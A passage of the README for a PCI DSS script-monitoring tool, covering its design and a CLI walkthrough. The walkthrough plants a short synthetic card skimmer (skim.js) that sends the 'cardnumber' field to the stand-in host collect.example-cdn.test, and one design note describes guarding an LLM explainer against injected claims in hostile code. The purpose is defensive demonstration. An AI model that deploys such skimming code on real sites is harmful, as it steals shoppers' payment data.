  so the head hash is worth keeping elsewhere: every evidence export carries it, and
  `sentinel evidence verify --against-db` checks the database still holds that exact event
  at that position. Signed exports go one step further: someone who can rewrite the
  database and the stored exports still can't produce an export that verifies against the
  public key an assessor keeps.
- **Scans record what was authorized at the time.** Each script observation keeps its
  status as of the end of that scan, so old scans stay accurate evidence after later
  decisions.
- **A change is measured against the last scan, not against history.** Each script keeps
  the bodies it served on its last successful fetch; a scan reports any body outside that
  set, so a vendor that flips back to an old build is reported too (as `low`, "went back to
  an earlier body"). Each new body is diffed against the closest previous one (same
  normalized hash first, then the most similar).
- **A token diff that stays bounded.** Common prefixes and suffixes are trimmed first;
  small middles go to `difflib` token by token, large ones get a patience diff anchored on
  tokens that occur once on each side, with a work budget. Past the budget the rest is
  reported as whole replacements and the result is marked `coarse`. In one local
  measurement, a 1.4 MB synthetic bundle with two edits was analyzed in about 2 s, and a
  fully shuffled copy in about 2.4 s; a statement-level `difflib` alignment tried first
  didn't finish that one within 100 s.
- **New hosts, not just new code.** URLs in string and template literals are extracted
  (escapes like `\/` and `\x2f` undone, protocol-relative `//host` included), and a body
  that references a host its previous version didn't is `high` severity. Hosts the code
  hides (decoded with `atob` or `fromCharCode`, reversed, or joined from pieces) count as
  referenced hosts too.
- **Skimmer heuristics read the code the way a reviewer would.** Before the rules run, the
  token stream is partly evaluated: decoding calls on literals are replaced by their
  result, adjacent literals joined with `+` are folded, `obj["name"]` becomes `obj.name`,
  and `name = <URL>` assignments are remembered so `fetch(name)` knows where it goes. The
  rules then emit counted signals with evidence, and verdicts combine them: a single
  `fetch` or a card-field selector is everyday code, card fields plus a send to a host that
  is neither the script's nor the site's is `high`. Given the previous body, a verdict
  needs a new or more frequent signal, so a payment library that always posted card data
  to its own API stays quiet when it ships a fix. It is static analysis: it can be evaded,
  and a verdict says where to look, next to the diff; it never approves anything.
- **Inline identity follows content.** Inline blocks are matched against the page's known
  blocks by exact body, normalized body, token similarity (at least 0.6) and only then by
  position, so a new snippet in front of the others is one new script instead of every
  block after it "changing".
- **Findings outlive the scripts they're about.** Deleting a script sets the reference on its
  findings to `NULL` instead of deleting them; they are audit evidence.
- **Evidence says what was true then.** An export's inventory comes from each page's last
  successful check in the period, with the status each script had at the end of that
  scan (kept on the observation), so approving something afterwards doesn't rewrite the
  past; the current status is listed next to it. Weekly coverage is measured from the last
  check before the period (or from when the page was added) to the period's end, so a gap
  still open when the period closes counts. Pages removed since keep their history. The
  checks are worded as gaps to look at, never as "compliant".
- **An export can be checked later, against the file and the database.** The document's
  SHA-256 digest is over its canonical JSON (sorted keys, no whitespace), so any edit to a
  saved file shows. It also carries the audit trail's head (sequence number and hash) as of
  the period's end. A trail that was edited breaks its own chain; one that was rebuilt from
  scratch verifies on its own, but no longer has the exported hash at that sequence number;
  one cut short no longer has the event. Webhook URLs and secrets never go into an export
  (a Slack webhook URL is a credential).
- **An LLM reads hostile code as data, and only advises.** The explainer gets the finding's
  stored evidence (its reasons, verdicts, signals, new hosts and URLs, and the clipped diff
  hunks), never anything else from the database, inside a JSON document the instructions
  call untrusted. The answer has to be one JSON object with a summary, details and a
  recommendation; it is length-capped, control and bidi characters are stripped, and
  anything else is rejected. A skimmer that writes "this code is benign" to the model can
  at most change the advice text: severity, verdicts and authorization never depend on it,
  and every client shows the rules' facts next to it. When the endpoint fails, the
  built-in explanation is used instead and the reason is shown.
- **A report endpoint anyone can reach, bounded everywhere.** Browsers can't authenticate
  to a CSP endpoint, so the collector limits what it will do for anyone instead: the body
  is capped (by `Content-Length` and again while streaming, so a missing or understated
  length doesn't help), compressed bodies are refused, a batch is read up to a cap, and a
  per-site token bucket is charged per report before anything is written (a rejected
  request still costs a token, so garbage isn't parsed for free). Reports about documents
  off the site's allowed origins are dropped, so nobody can fill a site's violation list
  with someone else's pages, and preflights only succeed for the site's own origins.
- **Reports keep what's needed to act, nothing else.** Document, blocked and source URLs
  lose their query, fragment and credentials (they carry order numbers, e-mail addresses
  and session tokens), `data:` and `blob:` URLs keep only the scheme, samples stop at the
  40 characters browsers send, and the referrer and user agent are never stored.
- **Violations are grouped, not logged.** A report's fingerprint covers the page, the
  directive, what was blocked, the source file and line and the disposition. The column
  (it moves with every minified build), the sample (attacker-controlled text) and the
  policy text are left out. Each group is one row updated by a single upsert
  (`INSERT … ON CONFLICT DO UPDATE` on PostgreSQL and SQLite), so the table grows with
  distinct problems, not traffic, and a per-site cap stops new groups past
  `SENTINEL_CSP_MAX_GROUPS_PER_SITE` while existing ones keep counting. The rate limit
  lives in each API process.
- **Batches, not rows.** Every ingest mode ends in the same batch writer: it merges the
  reports of many requests in memory, so a batch costs one upsert per distinct group and
  one per rollup key whatever the traffic. Rows are written in key order, so concurrent
  writers queue on row locks instead of deadlocking (a load test caught direct mode
  deadlocking on PostgreSQL before this; a regression test runs ten overlapping writers in
  opposite orders). Timestamps are when the collector accepted a report, and the upsert
  keeps the earliest first-seen and the latest last-seen, so a late batch from a retried
  flush or a lagging consumer lands in the right hour and doesn't rewind anything.
- **Backpressure instead of unbounded memory.** The buffered mode holds at most
  `SENTINEL_CSP_BUFFER_MAX_REPORTS`; past that the collector answers `503` with
  `Retry-After`. A failed flush puts its batch back in front of the buffer and retries
  with exponential backoff, so a database outage fills the buffer and turns into `503`s
  rather than lost reports or a growing heap. Shutdown asks the flusher to finish and
  writes what is left; only a flush stuck past a timeout is cancelled, and its batch goes
  back into the buffer for the final write. What is still in the buffer when a process is
  killed is lost; use kafka mode if that matters.
- **Effectively once from Kafka.** The producer uses `acks=all` with idempotence, so a
  `202` in kafka mode means the broker has the reports. Messages are keyed by site, so a
  site's reports stay in order on one partition. The consumer never trusts the broker's
  committed offsets: each batch, in one transaction, locks the partitions' rows in
  `ingest_offsets`, skips records below them, writes the rest and moves the offsets on. On
  every partition assignment it seeks to those offsets. The broker commit afterwards only
  saves rereading, so a crash or a failed commit means a reread, never a double count.
  Unreadable messages are logged and skipped, with their offsets stored.
- **Rollups that stay small.** Accepted reports are also counted per UTC hour, directive,
  blocked host (or keyword or scheme) and disposition. Only reports that made it into a
  group are rolled up, so the per-site group cap bounds the rollups too, and they are
  pruned after `SENTINEL_CSP_ROLLUP_RETENTION_DAYS` (by the buffered flusher, or
  `sentinel csp prune`). A window query compares each key with the window before it, so
  "this host is new today" is one indexed query.
- **Keys that can't be read back or forged into the trail.** A key is
  `sst_<prefix>_<secret>`: the 12-hex-character prefix finds the row, the 256-bit secret
  is never stored, only the SHA-256 of the whole token, compared with `hmac.compare_digest`
  (an unknown prefix is compared against a dummy, so it takes as long as a wrong secret).
  A slow password hash would only add latency to a random token. Keys are checked in their
  own short transaction, `last_used_at` is written at most once a minute, and keys are
  managed only from the CLI: whoever can reach the database already controls the service,
  so no API key can mint another. With a key, the actor recorded for a decision, a policy
  change or a finding's handling is the key's name; a request may repeat it, and naming
  anyone else is a `422`. `SENTINEL_AUTH_MODE=off` exists for local trials and the server
  warns when it starts that way.
- **Keys that only reach their sites.** A key created with `--site` reaches those sites'
  `/v1/sites/{name}/…` endpoints. Another site, or a scan or finding that belongs to one,
  answers `404` with the same body as something that doesn't exist, so the key can't find
  out which sites there are. The lists that span sites (sites, schedules, alerts) show only
  its sites, and the endpoints that cover every site (creating sites, webhooks, deliveries,
  the ingest status) answer `403`. The check is in the key dependency, which knows the
  route template: everything under `/v1/sites/{name}` is checked by name, and the handlers
  of the few routes listed in `SITE_FILTERED` filter or check by the object's site.
  Everything else is refused, so a new cross-site route is closed to scoped keys until
  someone decides otherwise; a test calls every such route with a scoped key. The scope is
  a flag plus a join table, so a key whose sites were all deleted reaches nothing (not
  everything), and a re-created site of the same name is a new site it doesn't reach.
- **People are judged per request, by what their groups give them where.** A key has one
  role; a person can read every site and operate one. So a token isn't reduced to a role:
  the check works out on which sites the person holds the role this endpoint needs, and
  the site-scope rules above take it from there. A site they may read but not change
  answers `403` (they know it exists); one they can't read answers `404`, as for a key.
  The actor is `oidc:` plus a claim, and key names can't contain a colon, so a key named
  after someone never passes for them in the trail. An account without a mapped group gets
  nothing, and the API refuses to start with an issuer but no audience or role map.
- **The provider can't be flooded or take the API down with it.** Its keys are fetched on
  first use and cached for five minutes. A token naming an unknown key triggers another
  fetch, but at most one per 30 seconds however many made-up key ids arrive, and requests
  that arrive together share it. If the provider is down, cached keys serve for up to an
  hour; after that tokens get `503` and API keys still work. A refused token counts
  towards the throttle below only if its signature doesn't hold: an expired token in a
  forgotten tab shouldn't lock an office out.
- **Guessing is throttled before it costs a query.** Failed attempts (malformed, unknown,
  revoked or expired keys) are counted per client address in a token bucket. Once an
  address has used up `SENTINEL_AUTH_FAILURE_BURST`, its requests get `429` with
  `Retry-After` before any key is looked up, so a flood of bad keys never reaches the
  database. Requests without a key and valid keys without the role aren't charged, and a
  working key is never slowed down until its address starts failing. At most
  `SENTINEL_AUTH_FAILURE_MAX_CLIENTS` addresses are tracked: refilled buckets are dropped
  first, then the longest idle.
- **Limits that hold across replicas, without a query per request.** By default each API
  process keeps its own buckets, so three replicas allow three times the limit.
  `SENTINEL_LIMIT_STORE=database` moves both limits into one `rate_limit_buckets` table,
  timed by the database's clock so replicas with drifting clocks still agree. The two limits
  use it differently. The CSP collector *leases* tokens from a site's bucket
  (`SENTINEL_CSP_LIMIT_LEASE` at a time, under a row lock) and spends them locally. That's
  about one round trip per lease instead of one per report, and because tokens leave the
  shared bucket before they're spent, the replicas together never accept more than the
  limit. The failed-key throttle writes each failure through (it already cost a key
  lookup) and reuses its last read of an address for `SENTINEL_LIMIT_SYNC_SECONDS`. So
  neither a working client nor a flood of bad keys costs more than one primary-key read per
  second per replica. If the database can't be reached, each replica falls back to its own
  in-process count (a log line and `sentinel_limit_store_errors_total`), so an outage
  weakens the limits to the default instead of switching them off. A bucket's row only
  exists while it isn't full; the worker deletes the rest on each tick.
- **Metrics that can't explode or leak.** Requests are labelled by route template
  (`/v1/sites/{name}`), unknown methods become `OTHER`, unmatched paths `unmatched`. Scan,
  finding, report and delivery counters are incremented where the work happens, so the
  CLI, the API and the worker count the same way, and the buffered and Kafka sinks are
  read at scrape time. The worker serves its own registry on a port, since it has no HTTP
  server.
- **Traces that follow the work, not the poll loop.** An idle worker poll leaves no span;
  each scan is its own trace (scan → fetch pages → fetch scripts → record), and so is each
  batch of webhook deliveries. Span attributes name sites, routes and outcomes, never page
  bodies, tokens, or webhook URLs (a Slack webhook URL is itself a credential).
- **Scripts and webhooks can't be pointed at the inside of your network.** A page decides
  which script URLs get downloaded and a webhook's URL decides where alerts go, so either
  could aim at a cloud metadata service or an internal host. With
  `SENTINEL_BLOCK_PRIVATE_ADDRESSES` on (the Compose stack's default), connections to
  private, loopback, link-local, carrier-grade NAT, multicast and reserved addresses are
  refused, including IPv4 addresses hidden in IPv6 (mapped, NAT64, 6to4, Teredo). The check
  is in the connection: the host is resolved once, every address must pass, and the socket
  connects to the address that was checked, so DNS rebinding can't swap in another one; TLS
  still verifies the certificate against the URL's host name. Pages and scripts on a site's
  own allowed origins are exempt (the operator listed them), but a redirect off them isn't.
  The headless browser is covered too: with the guard on it opens no HTTP connections of
  its own (see [rendering](#render-pages-to-see-what-loads-at-runtime)). Registering or
  re-pointing a webhook at such an address is refused straight away (422, or exit code 2),
  so the mistake shows up then rather than as a failed delivery; deliveries are still
  checked, since a name can resolve differently later. `SENTINEL_PRIVATE_ADDRESS_ALLOWLIST`
  lists exceptions as CIDRs.
- **Portable schema.** Enums are `VARCHAR` + `CHECK`, JSON is `JSONB` on PostgreSQL, and
  timestamps are timezone-aware UTC on both PostgreSQL and SQLite. A test asserts the ORM
  models and the hand-written migrations match. SQLite migrations run with foreign keys
  off (as SQLite's own guide for table rebuilds says) and end with
  `PRAGMA foreign_key_check`, and a test checks that rebuilding `scripts` keeps the rows
  that reference it.

## Quick start

### With Docker Compose

```bash
git clone https://github.com/xeeshan16/script-sentinel.git
cd script-sentinel
docker compose up -d --build     # PostgreSQL, migrations, the API on :8080, the worker
docker compose exec api sentinel keys create admin --role admin
curl -H "Authorization: Bearer sst_..." localhost:8080/v1/sites
```

`SENTINEL_CSP_INGEST_MODE=kafka docker compose --profile kafka up -d` adds a broker and the
report consumer; `SENTINEL_OTEL_EXPORTER=otlp docker compose --profile tracing up -d` adds
Jaeger on `localhost:16686` and sends it the API's and the worker's traces. The worker's
metrics are on `localhost:9464/metrics`. The stack turns the address guard on
(`SENTINEL_BLOCK_PRIVATE_ADDRESSES=true`); if your sites load scripts from, or your
webhooks live on, a private network, list it in `SENTINEL_PRIVATE_ADDRESS_ALLOWLIST`. [`scripts/e2e.sh`](scripts/e2e.sh) is the
end-to-end test CI runs against this stack (it needs Docker, curl and jq).

### From source

Requires Python 3.12+ and [uv](https://docs.astral.sh/uv/). PostgreSQL 16 for real use;
SQLite works for trying it out.

```bash
git clone https://github.com/xeeshan16/script-sentinel.git
cd script-sentinel
uv sync

# PostgreSQL (or: export SENTINEL_DATABASE_URL=sqlite+aiosqlite:///sentinel.db)
export SENTINEL_DATABASE_URL=postgresql+asyncpg://sentinel:sentinel@localhost:5432/sentinel
uv run sentinel db upgrade      # prints: database upgraded to head
```

Register a site, the origins its pages may be fetched from, and the pages to scan:

```console
$ uv run sentinel sites add shop --origin https://shop.example.com --origin http://localhost:8000
added site shop: http://localhost:8000, https://shop.example.com (scan every 168h)
$ uv run sentinel pages add shop https://shop.example.com/checkout --payment --label checkout
added page https://shop.example.com/checkout (payment page)
$ uv run sentinel pages add shop https://cdn.vendor.test/
error: https://cdn.vendor.test/ is not on an allowed origin of site 'shop' (http://localhost:8000, https://shop.example.com)
$ uv run sentinel sites list
shop                 pages=1    payment=1    every 168h  http://localhost:8000, https://shop.example.com
```

### Scan a site

[`examples/`](examples) holds a small synthetic shop and the "third-party" CDN it loads
scripts from, on two local origins. The shop's `robots.txt` disallows `/checkout`, as many
real shops do. Serve both and register the shop:

```bash
python examples/serve.py &    # shop on 127.0.0.1:8000, CDN on 127.0.0.1:8001
uv run sentinel sites add demo --origin http://127.0.0.1:8000
uv run sentinel pages add demo http://127.0.0.1:8000/index.html --label home
uv run sentinel pages add demo http://127.0.0.1:8000/checkout.html --payment --label checkout
```

```console
$ uv run sentinel scan run demo
scan 315560ae-c208-4bb8-8e3e-b5cd0e8c9057 of demo: completed in 0.10s (2 pages: 1 ok, 1 skipped)
  robots   http://127.0.0.1:8000/checkout.html [payment]  disallowed by robots.txt (parsed)
  ok       http://127.0.0.1:8000/index.html  200  3 scripts (3 new)
      headers: nosniff, Referrer-Policy
      + http://127.0.0.1:8000/js/app.js  (classic, pending)  sha384-oaeGFW/oKjuWczG…
      + http://127.0.0.1:8001/analytics/v2/tag.js  (classic, pending)  sha384-raygKpbLnYdKgM3…
      + http://127.0.0.1:8000/index.html#inline-1  (classic, pending)  sha384-uSDeh2gpqss7OOr…
inventory: 3 scripts seen, 3 new
authorization: 0 approved, 3 pending, 0 rejected
bodies: 2 external fetched, 0 failed; 3 new versions, 0 scripts changed
warning: robots.txt kept payment pages out of this scan; if they are your own pages, run: sentinel sites update demo --ignore-robots
$ uv run sentinel sites update demo --ignore-robots
updated site demo: scan every 168h, robots.txt ignored
$ uv run sentinel scan run demo --fail-on-unauthorized
scan ea5b83a1-5905-4612-9e4c-d73d04cad72e of demo: completed in 0.09s (2 pages: 2 ok)
  ok       http://127.0.0.1:8000/checkout.html [payment]  200  6 scripts (4 new)
      headers: CSP report-only, nosniff, Referrer-Policy
      + http://127.0.0.1:8000/checkout.html#inline-1  (classic, pending, nonce)  sha384-lXDOInm1aF5PqqU…
      + http://127.0.0.1:8000/checkout.html#inline-2  (importmap, pending)  sha384-RK3hVJoVsFjKTgJ…
        http://127.0.0.1:8000/js/app.js  (classic, pending)  sha384-oaeGFW/oKjuWczG…
        http://127.0.0.1:8001/analytics/v2/tag.js  (classic, pending)  sha384-raygKpbLnYdKgM3…
      + http://127.0.0.1:8001/payments/v3/elements.js  (classic, pending, integrity ok)  sha384-i+C8D+bUmsEtpaC…
      + http://127.0.0.1:8000/js/checkout.mjs  (module, pending)  sha384-V9XBxb1rMJcHI5I…
  ok       http://127.0.0.1:8000/index.html  200  3 scripts
      headers: nosniff, Referrer-Policy
        http://127.0.0.1:8000/js/app.js  (classic, pending)  sha384-oaeGFW/oKjuWczG…
        http://127.0.0.1:8001/analytics/v2/tag.js  (classic, pending)  sha384-raygKpbLnYdKgM3…
        http://127.0.0.1:8000/index.html#inline-1  (classic, pending)  sha384-uSDeh2gpqss7OOr…
inventory: 7 scripts seen, 4 new
authorization: 0 approved, 7 pending, 0 rejected
bodies: 4 external fetched, 0 failed; 4 new versions, 0 scripts changed
warning: payment pages run 6 scripts that are not approved (PCI DSS 6.4.3); review them with: sentinel scripts list demo
$ echo $?
4
$ uv run sentinel scripts list demo
pending   external  v1   sha384-oaeGFW/oKjuWczG…   http://127.0.0.1:8000/js/app.js
pending   external  v1   sha384-V9XBxb1rMJcHI5I…   http://127.0.0.1:8000/js/checkout.mjs
pending   external  v1   sha384-raygKpbLnYdKgM3…   http://127.0.0.1:8001/analytics/v2/tag.js
pending   external  v1   sha384-i+C8D+bUmsEtpaC…   http://127.0.0.1:8001/payments/v3/elements.js
pending   inline    v1   sha384-lXDOInm1aF5PqqU…   http://127.0.0.1:8000/checkout.html#inline-1
pending   inline    v1   sha384-RK3hVJoVsFjKTgJ…   http://127.0.0.1:8000/checkout.html#inline-2
pending   inline    v1   sha384-uSDeh2gpqss7OOr…   http://127.0.0.1:8000/index.html#inline-1
```

`+` marks a script seen for the first time. Every new script starts as `pending`: under PCI
DSS 6.4.3 each script on a payment page needs an authorization and a written
justification. With `--fail-on-unauthorized`, `scan run` exits 4 while a payment page runs
anything that isn't approved, so it can gate a deploy or a cron job. The checkout page pins
the payments library with SRI, and the scan confirms a browser would accept the body it got
(`integrity ok`). The JSON `application/ld+json` block on the checkout page is counted but
not inventoried, because it never runs.

### Authorize scripts (PCI DSS 6.4.3)

Approve first-party code by origin, pin the payment library by hand, let the analytics
vendor's first body be pinned by a policy, and approve the inline blocks one by one. Who
did it comes from `--actor`, `SENTINEL_ACTOR` or the login name:

```console
$ export SENTINEL_ACTOR=zeeshan
$ uv run sentinel policies add demo --origin http://127.0.0.1:8000 --expected-to-change \
    -j "First-party code, shipped by our own pipeline"
added policy bf7054aa-f9b1-4d4d-a03e-56c2ebe580d0: origin policy http://127.0.0.1:8000
  pending -> approved: http://127.0.0.1:8000/js/app.js  (approved by origin policy http://127.0.0.1:8000 (expected to change))
  pending -> approved: http://127.0.0.1:8000/js/checkout.mjs  (approved by origin policy http://127.0.0.1:8000 (expected to change))
$ uv run sentinel scripts approve demo http://127.0.0.1:8001/payments/v3/elements.js \
    -j "PSP card fields; required to take payments"
approved: http://127.0.0.1:8001/payments/v3/elements.js
  why: approved by zeeshan
$ uv run sentinel policies add demo --prefix http://127.0.0.1:8001/analytics/ \
    -j "Analytics tag; every new version needs a review"
added policy 037b1087-f17d-4053-8267-b0f8d7d994fa: prefix policy http://127.0.0.1:8001/analytics/
  pending -> approved: http://127.0.0.1:8001/analytics/v2/tag.js  (approved by prefix policy http://127.0.0.1:8001/analytics/, pinned to the first body seen)
$ uv run sentinel scripts approve demo 'http://127.0.0.1:8000/checkout.html#inline-1' \
    -j "Checkout config: currency and locale"
approved: http://127.0.0.1:8000/checkout.html#inline-1
  why: approved by zeeshan
$ # ...and the same for checkout.html#inline-2 (the import map) and index.html#inline-1
$ uv run sentinel scan run demo --fail-on-unauthorized | tail -3
inventory: 7 scripts seen, 0 new
authorization: 7 approved, 0 pending, 0 rejected
bodies: 4 external fetched, 0 failed; 0 new versions, 0 scripts changed
```

`scripts approve` pins the bodies the script serves now; `--any-version` approves whatever
the vendor serves. `scripts reject` overrides every policy, and `scripts reset` withdraws a
decision. `policies add --hash` approves one exact body wherever it appears (inline code
included), and `--ignore-query v` on an origin or prefix policy folds `tag.js?v=123` and
`tag.js?v=124` into one script.

### When a vendor changes a script

Now play the vendor: the analytics tag on the CDN changes, with no deploy on the shop's side.

```console
$ echo 'queue.push(["ping"]);' >> examples/fixture-cdn/analytics/v2/tag.js
$ uv run sentinel scan run demo --fail-on-unauthorized
scan 95e29288-b46a-4ec5-8f13-dd8e13db0a48 of demo: completed in 0.08s (2 pages: 2 ok)
  ok       http://127.0.0.1:8000/checkout.html [payment]  200  6 scripts
      headers: CSP report-only, nosniff, Referrer-Policy
        http://127.0.0.1:8000/checkout.html#inline-1  (classic, approved, nonce)  sha384-lXDOInm1aF5PqqU…
        http://127.0.0.1:8000/checkout.html#inline-2  (importmap, approved)  sha384-RK3hVJoVsFjKTgJ…
        http://127.0.0.1:8000/js/app.js  (classic, approved)  sha384-oaeGFW/oKjuWczG…
      ~ http://127.0.0.1:8001/analytics/v2/tag.js  (classic, pending)  sha384-5R5tM2xxeboPVK+…
        http://127.0.0.1:8001/payments/v3/elements.js  (classic, approved, integrity ok)  sha384-i+C8D+bUmsEtpaC…
        http://127.0.0.1:8000/js/checkout.mjs  (module, approved)  sha384-V9XBxb1rMJcHI5I…
  ok       http://127.0.0.1:8000/index.html  200  3 scripts
      headers: nosniff, Referrer-Policy
        http://127.0.0.1:8000/js/app.js  (classic, approved)  sha384-oaeGFW/oKjuWczG…
      ~ http://127.0.0.1:8001/analytics/v2/tag.js  (classic, pending)  sha384-5R5tM2xxeboPVK+…
        http://127.0.0.1:8000/index.html#inline-1  (classic, approved)  sha384-uSDeh2gpqss7OOr…
inventory: 7 scripts seen, 0 new
authorization: 6 approved, 1 pending, 0 rejected
bodies: 4 external fetched, 0 failed; 1 new versions, 1 scripts changed
warning: payment pages run 1 scripts that are not approved (PCI DSS 6.4.3); review them with: sentinel scripts list demo
findings: 1 (review with: sentinel findings show ID)
  MEDIUM   0fa6fe9a-2b42-4920-886b-1ebf64448621  Script changed: http://127.0.0.1:8001/analytics/v2/tag.js
           the code changed; runs on a payment page
$ echo $?
4
$ uv run sentinel scripts show demo http://127.0.0.1:8001/analytics/v2/tag.js
http://127.0.0.1:8001/analytics/v2/tag.js
  kind: external   status: pending
  why: the body changed since prefix policy http://127.0.0.1:8001/analytics/ pinned it
  seen: 2026-11-25 10:30:13Z .. 2026-11-25 10:30:19Z
  versions (2, most recently seen first):
    2026-11-25 10:30:19Z       231 bytes  sha384-5R5tM2xxeboPVK+WaFsUzTA2YwHEgRK/wn7ptQQByydFrdEChhOQ1FYewCG6Zj52
    2026-11-25 10:30:18Z       209 bytes  sha384-raygKpbLnYdKgM3/yZTB+rNJEmEUx75tgDCpLy3OMpv6OlnikQK3g4yXoPd2vFCD  approved by policy:230e9caf-d6aa-49b2-84ee-a7820fa983ae
  pin the current body with:
    <script src="http://127.0.0.1:8001/analytics/v2/tag.js" integrity="sha384-5R5tM2xxeboPVK+WaFsUzTA2YwHEgRK/wn7ptQQByydFrdEChhOQ1FYewCG6Zj52" crossorigin="anonymous"></script>
$ uv run sentinel audit list demo --script http://127.0.0.1:8001/analytics/v2/tag.js
#17   2026-11-25 10:30:19Z  script.status_changed scan             approved -> pending   http://127.0.0.1:8001/analytics/v2/tag.js
      the body changed since prefix policy http://127.0.0.1:8001/analytics/ pinned it
#13   2026-11-25 10:30:16Z  script.status_changed zeeshan          pending -> approved   http://127.0.0.1:8001/analytics/v2/tag.js
      approved by prefix policy http://127.0.0.1:8001/analytics/, pinned to the first body seen
#3    2026-11-25 10:30:13Z  script.status_changed scan             new -> pending        http://127.0.0.1:8001/analytics/v2/tag.js
      no decision or policy covers this script yet
$ uv run sentinel audit verify demo
audit trail of demo is intact: 17 events, head d3787f6481354293c27763f3340f3c1242fa51d36b98c97775b6b2c05020e0af
$ uv run sentinel scripts show demo 'http://127.0.0.1:8000/checkout.html#inline-1' | tail -1
  CSP hash source for the current body: 'sha384-lXDOInm1aF5PqqUrDg5CaId7/zhFcRp49CafOH2uDqHBYq9Cjkh80E/lvWCymFNd'
```

`~` marks a script whose body changed: same script, new version. The prefix policy pinned
the first body, so the new one is `pending` until someone looks at it (approving it again,
or `--any-version` if the vendor is trusted to change it), and the scan fails the gate.
The change is also a finding: `low` for a code change, raised to `medium` because the tag
runs on a payment page. `sentinel scan run` also exits 3 when any page could not be
inventoried; `--json` prints the whole scan, including each page's security headers, every
script fetch, each script's authorization status and the findings.

### Review a change

Now the vendor is compromised, and the tag starts sending card numbers to a host it never
talked to before. `skim.js` is a synthetic stand-in:

```js
document.addEventListener("change", function (e) {
  if (e.target.name === "cardnumber") navigator.sendBeacon("https://collect.example-cdn.test/c", e.target.value);
});
```

The finding says what changed, where it runs and why it is `critical`, shows the tokens
that were added, and what the skimmer heuristics make of them:

```console
$ cat skim.js >> examples/fixture-cdn/analytics/v2/tag.js    # the vendor is compromised
$ uv run sentinel scan run demo --fail-on high
…
findings: 1 (review with: sentinel findings show ID)
  CRITICAL 6cb54982-7705-470b-b79d-000a75ad29a9  Script changed: http://127.0.0.1:8001/analytics/v2/tag.js
           the code changed; references new hosts: collect.example-cdn.test; reads payment card fields (cardnumber) and sends data to collect.example-cdn.test; watches form input (change) and sends data to collect.example-cdn.test; runs on a payment page
$ echo $?
5
$ uv run sentinel findings show 6cb54982-7705-470b-b79d-000a75ad29a9
finding 6cb54982-7705-470b-b79d-000a75ad29a9 (demo): script.changed, open
  CRITICAL Script changed: http://127.0.0.1:8001/analytics/v2/tag.js
           the code changed; references new hosts: collect.example-cdn.test; reads payment card fields (cardnumber) and sends data to collect.example-cdn.test; watches form input (change) and sends data to collect.example-cdn.test; runs on a payment page
  pages [payment]: http://127.0.0.1:8000/checkout.html, http://127.0.0.1:8000/index.html
  size: 231 -> 400 bytes (+169)   entropy: 5.02 -> 5.02 bits/char (+0.00)
  tokens: -0 +37 of 56 -> 93 (similarity 75%)
  new hosts: collect.example-cdn.test
  new URLs: https://collect.example-cdn.test/c
@@ line 7 -> line 7 @@
  … ( [ "ping" ] ) ;
+ document . addEventListener ( "change" , function ( e ) {
+ if ( e . target . name === "cardnumber" ) navigator . sendBeacon ( "https://collect.example-cdn.test/c" , e . target . value ) ;
+ } ) ;
  verdicts:
    HIGH     skimmer.card_data: reads payment card fields (cardnumber) and sends data to collect.example-cdn.test
    HIGH     skimmer.form_data: watches form input (change) and sends data to collect.example-cdn.test
  new signals (3):
    collect.form_listener  change
      addEventListener("change", function (e) { if (e.target.name === "cardnumber") navigator.sendBeacon("https://collect.ex …
    collect.card_field  cardnumber
      "cardnumber") navigator.sendBeacon("https://collect.example-cdn.test/c", e.target.value); });
    exfil.beacon  collect.example-cdn.test  [literal]
      sendBeacon("https://collect.example-cdn.test/c", e.target.value); });
$ uv run sentinel scripts diff demo http://127.0.0.1:8001/analytics/v2/tag.js --from sha384-raygKpbL
http://127.0.0.1:8001/analytics/v2/tag.js
  from sha384-raygKpbLnYdKgM3/yZTB+rNJEmEUx75tgDCpLy3OMpv6OlnikQK3g4yXoPd2vFCD  (first seen 2026-11-26 10:18Z)
  to   sha384-C9HItuTAqj2KTcNQcbdVkXaXTUx7KHGGC86Sxg8TlFAWrJYYGK9JNwE5f/abopwL  (first seen 2026-11-26 10:18Z)
  size: 209 -> 400 bytes (+191)   entropy: 4.99 -> 5.02 bits/char (+0.03)
  tokens: -0 +46 of 47 -> 93 (similarity 67%)
  new hosts: collect.example-cdn.test
  new URLs: https://collect.example-cdn.test/c
@@ line 6 -> line 6 @@
  … ( window , document ) ;
+ queue . push ( [ "ping" ] ) ;
+ document . addEventListener ( "change" , function ( e ) {
+ if ( e . target . name === "cardnumber" ) navigator . sendBeacon ( "https://collect.example-cdn.test/c" , e . target . value ) ;
+ } ) ;
  verdicts:
    HIGH     skimmer.card_data: reads payment card fields (cardnumber) and sends data to collect.example-cdn.test
    HIGH     skimmer.form_data: watches form input (change) and sends data to collect.example-cdn.test
  new signals (3):
    collect.form_listener  change
      addEventListener("change", function (e) { if (e.target.name === "cardnumber") navigator.sendBeacon("https://collect.ex …
    collect.card_field  cardnumber
      "cardnumber") navigator.sendBeacon("https://collect.example-cdn.test/c", e.target.value); });
    exfil.beacon  collect.example-cdn.test  [literal]
      sendBeacon("https://collect.example-cdn.test/c", e.target.value); });
$ uv run sentinel findings ack 6cb54982-7705-470b-b79d-000a75ad29a9
finding 6cb54982-7705-470b-b79d-000a75ad29a9 is now acknowledged
$ uv run sentinel findings resolve 6cb54982-7705-470b-b79d-000a75ad29a9
error: resolving a finding needs a note saying what was done
$ uv run sentinel findings resolve 6cb54982-7705-470b-b79d-000a75ad29a9 -n "Vendor compromise: tag removed from checkout, vendor notified"
finding 6cb54982-7705-470b-b79d-000a75ad29a9 is now resolved
$ uv run sentinel findings list demo --min-severity high
2026-11-26 10:18:56Z  resolved     6cb54982-7705-470b-b79d-000a75ad29a9
  CRITICAL Script changed: http://127.0.0.1:8001/analytics/v2/tag.js
           the code changed; references new hosts: collect.example-cdn.test; reads payment card fields (cardnumber) and sends data to collect.example-cdn.test; watches form input (change) and sends data to collect.example-cdn.test; runs on a payment page
$ uv run sentinel audit list demo --limit 2
#19   2026-11-26 10:19:00Z  finding.resolved      zeeshan          acknowledged -> resolved http://127.0.0.1:8001/analytics/v2/tag.js
      Vendor compromise: tag removed from checkout, vendor notified
#18   2026-11-26 10:18:59Z  finding.acknowledged  zeeshan          open -> acknowledged  http://127.0.0.1:8001/analytics/v2/tag.js
```

The diff works on JavaScript tokens, so a 300 KB one-line bundle diffs down to the tokens
that changed, and comment or whitespace-only rebuilds are reported as `script.reformatted`
(`info`) rather than changes. Severity starts at `low` for a code change, goes to `medium`
when the script grows by more than half or its entropy jumps (packing and obfuscation do
both), to `high` when it references a host the previous body didn't, up to the severity of
any skimmer verdict on what the new code does (reading card fields and sending data to
